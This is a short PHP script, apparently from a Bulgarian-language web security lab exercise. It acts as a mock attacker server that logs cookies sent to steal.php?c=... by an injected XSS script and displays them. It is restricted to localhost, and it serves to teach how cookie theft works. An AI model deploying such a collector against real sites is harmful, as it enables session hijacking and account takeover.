<?php
// Упражнение 6: „сървърът на нападателя“, който получава откраднатите бисквитки.
//   steal.php?c=...  - записва получените бисквитки (така го извиква вмъкнатият скрипт)
//   steal.php        - показва какво е получено досега
require_once __DIR__ . '/../localhost_only.php';

$logFile = __DIR__ . '/stolen_cookies.txt';

if (isset($_GET['c'])) {
    file_put_contents($logFile, date('Y-m-d H:i:s') . '  ' . $_GET['c'] . PHP_EOL, FILE_APPEND);
    exit;
}

$stolenCookies = is_file($logFile) ? file_get_contents($logFile) : 'Все още няма получени бисквитки.';
?>
<!DOCTYPE html>
<html lang="bg">
<head>
    <meta charset="UTF-8">
    <title>Откраднати бисквитки</title>
</head>
<body style="font-family: Consolas, monospace; background: #111; color: #0f0; padding: 20px">
    <h1>Получени бисквитки</h1>
    <pre><?= htmlspecialchars($stolenCookies) ?></pre>
</body>
</html>
